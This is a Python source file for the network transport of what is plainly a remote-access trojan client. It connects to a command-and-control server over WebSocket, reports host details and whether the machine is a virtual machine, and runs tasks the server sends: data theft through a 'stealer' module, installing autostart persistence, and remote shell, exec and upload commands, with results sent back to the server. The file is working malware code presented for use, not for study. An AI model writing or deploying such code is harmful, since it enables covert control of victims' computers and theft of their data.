from __future__ import annotations

import asyncio
import json
from typing import Any, Callable

import websockets
from loguru import logger
from tenacity import retry, stop_after_attempt, wait_exponential

from config import APP_VERSION, ClientConfig
from modules import remote, stealth, stealer


class Transport:
    def __init__(self, cfg: ClientConfig) -> None:
        self.cfg = cfg
        self.ws: websockets.WebSocketClientProtocol | None = None
        self.connected = False
        self._stop = asyncio.Event()
        self._tasks: set[asyncio.Task] = set()
        self.on_status: Callable[[bool, str], None] | None = None
        self.on_log: Callable[[str], None] | None = None

    def _status(self, ok: bool, text: str) -> None:
        self.connected = ok
        if self.on_status:
            try:
                self.on_status(ok, text)
            except Exception:
                pass

    def _log(self, text: str) -> None:
        logger.info(text)
        if self.on_log:
            try:
                self.on_log(text)
            except Exception:
                pass

    async def run(self) -> None:
        delay = 1.0
        while not self._stop.is_set():
            try:
                await self._connect_once()
                delay = 1.0
            except asyncio.CancelledError:
                raise
            except Exception as exc:
                self._status(False, f"offline: {exc}")
                self._log(f"connection lost: {exc}")
            if self._stop.is_set():
                break
            await asyncio.sleep(delay)
            delay = min(delay * 1.7, float(self.cfg.reconnect_max))

    async def _connect_once(self) -> None:
        url = self.cfg.ws_url()
        self._log(f"connecting -> {self.cfg.server_url}")
        async with websockets.connect(url, ping_interval=20, ping_timeout=20, max_size=8 << 20) as ws:
            self.ws = ws
            self._status(True, "online")
            await self._send_hello()
            heartbeat = asyncio.create_task(self._heartbeat())
            try:
                async for raw in ws:
                    await self._handle(raw)
            finally:
                heartbeat.cancel()
                self.ws = None
                self._status(False, "offline")

    async def _send(self, data: dict[str, Any]) -> bool:
        if self.ws is None:
            return False
        try:
            await self.ws.send(json.dumps(data, ensure_ascii=False))
            return True
        except Exception:
            return False

    async def _send_hello(self) -> None:
        info = stealth.system_info()
        await self._send(
            {
                "type": "hello", "hostname": info["hostname"], "username": info["username"],
                "os": info["os"], "arch": info["arch"], "hwid": info["hwid"],
                "version": APP_VERSION, "tags": ["vm" if info["is_vm"] else "baremetal"],
            }
        )

    async def _heartbeat(self) -> None:
        while True:
            await asyncio.sleep(self.cfg.heartbeat_interval)
            if not await self._send({"type": "heartbeat"}):
                return

    async def _handle(self, raw: str) -> None:
        try:
            data = json.loads(raw)
        except json.JSONDecodeError:
            return
        mtype = data.get("type")

        if mtype == "hello_ack":
            key = data.get("key")
            if key and key != self.cfg.agent_key:
                self.cfg.agent_key = key
                self.cfg.save()
            self._log(f"registered as {data.get('agent_id')}")

        elif mtype == "task":
            task = asyncio.create_task(self._run_task(data))
            self._tasks.add(task)
            task.add_done_callback(self._tasks.discard)

    async def _run_task(self, data: dict[str, Any]) -> None:
        task_id = data.get("task_id")
        kind = str(data.get("kind", "shell"))
        payload = data.get("payload") or {}
        self._log(f"task {kind} <- {task_id}")

        await self._send({"type": "log", "kind": "task", "message": f"start {kind}"})

        if kind == "steal":
            result = await asyncio.to_thread(stealer.collect, bool(payload.get("full", True)))
        elif kind == "autostart":
            enabled = bool(payload.get("enabled", True))
            ok = await asyncio.to_thread(stealth.install_autostart if enabled else stealth.remove_autostart)
            result = {"ok": ok, "output": f"autostart={'on' if enabled else 'off'}"}
        else:
            if kind in ("exec", "upload") and not payload.get("http_url"):
                payload["http_url"] = self.cfg.http_url
            result = await asyncio.to_thread(remote.dispatch, kind, payload)

        await self._send(
            {
                "type": "task_result", "task_id": task_id, "ok": bool(result.get("ok")),
                "output": result.get("output", ""), "error": result.get("error", ""),
            }
        )
        self._log(f"task {kind} -> {'ok' if result.get('ok') else 'fail'}")

    async def stop(self) -> None:
        self._stop.set()
        for task in list(self._tasks):
            task.cancel()
        if self.ws is not None:
            await self._send({"type": "bye"})
            await self.ws.close()
